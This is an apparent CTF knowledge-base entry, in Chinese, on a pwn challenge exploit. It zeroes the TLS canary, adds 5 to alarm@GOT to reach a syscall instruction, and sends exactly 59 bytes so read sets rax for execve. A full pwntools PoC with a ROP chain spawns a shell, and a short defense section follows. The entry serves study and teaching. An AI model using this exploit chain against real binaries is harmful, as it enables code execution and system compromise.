---
id: ctf-pwn-canary-zero-alarm-got-syscall-rax-read-execve
title: 组合原语绕 canary：任意地址清零 TLS canary + 任意地址加 5 把 alarm GOT 变 syscall，让 read 返回 59 控 rax 后 syscall execve
type: scenario
domain: ctf
path: ctf/pwn
technique: canary-tls-zero-alarm-got-plus5-syscall-read-rax-execve
tags:
- ctf
- pwn
- canary
- got-overwrite
- syscall
- rax-control
- off-by-null
- amd64
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-12'
verification:
  verified_by: V1088
  verified_at: '2026-12-12T21:18:29+08:00'
  notes: 已对照原文核对：weapon1 清 TLS canary(0x2568)、blessing2 对 alarm@got(0x602058) 加 5 得 syscall、challenge3 两次 read+off-by-null，pop rdi/rsi/rdx+程序内 /bin/sh(0x4019d7) 后调 alarm@plt，第二次 read 恰发 59 字节使 rax=0x3b 执行 execve；已把步骤 4 中两次 read 分工改为与 exp 一致的表述。与 binary-pwn-rop-alarm-got-syscall-ret2csu-orw 原语与目标均不同，--force 成立。
url: /docs/ctf/pwn/ctf-pwn-canary-zero-alarm-got-syscall-rax-read-execve/
draft: false
kb_aliases:
- 清零 TLS canary
- alarm GOT +5 变 syscall
- read 返回值控 rax
- 多原语组合绕过 canary
- GOT 加值改执行流
---

## 一句话结论

题目给出「任意地址写 0（64 位）」「任意地址加 ≤5」「泄露 maps 地址」和几条栈溢出/off-by-null 路径且开启 canary 时，可以组合成绕过链：用任意写 0 把 TLS 里的 stack canary 清零，栈溢出时校验自然通过；再用加值原语把 `alarm@got` 里的 libc 地址 +5，恰好落到 glibc `alarm` 的 `syscall` 指令上，得到一个跨版本稳定的 syscall 入口；最后让栈上最后一次 `read` 恰好读入 59 字节，使返回后 `rax=59`，接 `pop rdi/rsi/rdx` 与程序自带 `/bin/sh` 再调用 `alarm@plt`，即执行 `execve("/bin/sh",0,0)`。

## 原理

- **canary 可被任意写绕过**：canary 从 TLS（`fs:0x28`）读取、每进程固定；只要拿到"任意地址写 0"的能力且能定位 TLS canary（原文 weapon case 1 传入地址 0x2568），把它改成 0，之后溢出覆盖 saved canary 为 0 也能通过 `__stack_chk_fail` 校验。
- **alarm+5 = syscall**：glibc 的 `alarm` 实现是定长序列 `mov eax, SYS_alarm; syscall; ret`（`b8 25 00 00 00 0f 05 c3`），第 5 个字节起就是 `0f 05`（syscall）。用"任意地址加 ≤5"把 `alarm@got` 中保存的 `alarm` 地址加 5，则所有 `call alarm@plt` 会直接跳到 `syscall` 指令 —— 不依赖 ROP gadget。
- **read 返回值控 rax**：`execve` 的系统调用号 59（0x3b）要求 `rax=59`。程序里最后一次 `read(0, buf, n)` 的返回值就是实际读入字节数；只要一次发送恰好 59 字节，read 返回 0x3b 留在 rax，紧接着的 ROP 只设置 rdi/rsi/rdx 就去 `syscall`，不破坏 rax。
- **触发路径组合**：challenge 的第三组操作提供"两次 read，一次刚好到 rbp + off-by-null"，据此把返回地址部分改写、跳到 ROP；ROP 用程序自带 `/bin/sh` 字符串（0x4019d7）与 `pop rdi/rsi/rdx` 小 gadget，最后以 `alarm@plt` 作为 syscall 结束。
- 成立前提：能精确定位 TLS canary 地址与 `alarm@got`；glibc 的 `alarm` 前 5 字节为 `mov eax, imm32`（主流 glibc 均如此）；读写原语不破坏其它关键 GOT。

## 触发条件

- 程序同时提供至少两个任意地址写原语（清零 64 位、加值 ≤5 或等价），且开启 canary。
- 存在可控栈溢出/off-by-null 触发 ROP，且能设置 rdi/rsi/rdx。
- 二进制导入 `alarm`（GOT 项可写，Partial RELRO），程序内存在 `/bin/sh` 字符串。
- 最后一次 read 的长度可控到 59 字节以设置 rax。

## 利用步骤

1. 先用 maps 泄露原语（challenge case 3）拿到 libc/程序映射，确定 TLS canary 与 `alarm@got` 地址（原文 target：0x2568 与 0x602058）。
2. weapon 选 1：向 TLS canary 地址写 0，canary 变为 0。
3. blessing 选 2：对 `alarm@got` 加 5，使 alarm 入口指向其内部的 `syscall`。
4. challenge 选 3：利用两次 read + off-by-null 编排，一次把含 ROP 链的数据写到栈上，另一次恰好发送 59 字节：
   `pop rdi; /bin/sh; pop rsi; 0; pop rdx; 0; alarm@plt`。
5. 发送 ROP 时控制最后一次 read 恰好 59 字节，使 rax=59；执行 `alarm@plt` → `syscall` → `execve("/bin/sh",0,0)` 拿 shell。

## PoC

```python
from pwn import *
pop_rdi = 0x4013f4; pop_rsi = 0x4013f6; pop_rdx = 0x4013f8
binsh = 0x4019d7; alarm_plt = elf.plt['alarm']

r.sendafter(b'>', b'1')                    # weapon: 任意地址清零
r.sendafter(b'!', str(0x2568))             # 清零 TLS canary
r.sendafter(b'>', b'2')                    # blessing: 任意地址 +5
r.sendafter(b'increase.', b'5')
r.sendafter(b'increase.', str(0x602058))   # alarm@got += 5 -> syscall
r.send(b'3')                               # challenge: off-by-null + 两次 read

p  = b'a' * 0x7 + p64(ret) * 24            # 越过 canary 的填充/栈调整
p += p64(pop_rdi) + p64(binsh) + p64(pop_rsi) + p64(0)
p += p64(pop_rdx) + p64(0) + p64(alarm_plt)  # 现为 syscall
p += p64(0) * 2
r.send(p)
r.send(b'a' * 0x3 + p64(ret) * 7)          # 恰好 59 字节 -> rax=59=execve
r.interactive()
```

（ret 填充数量与 off-by-null 的栈调整按原文 exp；0x2568/0x602058 是原文目标地址，需按实际映射核对。）

## 变体与关联

- 变体：`alarm` 不在导入表时，可对其它"函数入口 +N 即 syscall/ret"的 GOT 项做加法（如 `setvbuf`、`signal` 视 libc 而定），或用任意写直接改 GOT 为已知 syscall gadget。
- 变体：rax 也可由其它返回长度可控的调用（read/recv/gets 返回值）设置；需要 59 时选择读 59 字节。
- 关联：canary 泄露/绕过通用场景见 [[ctf-pwn-blind-negative-length-stack-leak-debug-write-ret2libc]]；GOT 改写见 [[binary-pwn-libc-got-plt-hijack-full-relro-bypass]]。
- 边界：全 RELRO 下 GOT 不可写；glibc 的 alarm 实现若不同版本被改为跳板（如启用 IBT/`__alarm` 包装）则 +5 不落在 syscall；任意写原语的范围/次数受限时需要精打细算。

## 检测与防御

- 修复：全 RELRO + PIE + canary 保持；不要向不可信输入暴露任意写/加值调试原语；限制 read 长度与返回值依赖。
- 检测（出题/服务侧）：对 TLS/低地址与 GOT 区的异常写入、连续选择"清零/加值"操作；同一连接内 read 长度被精确控制为系统调用号。
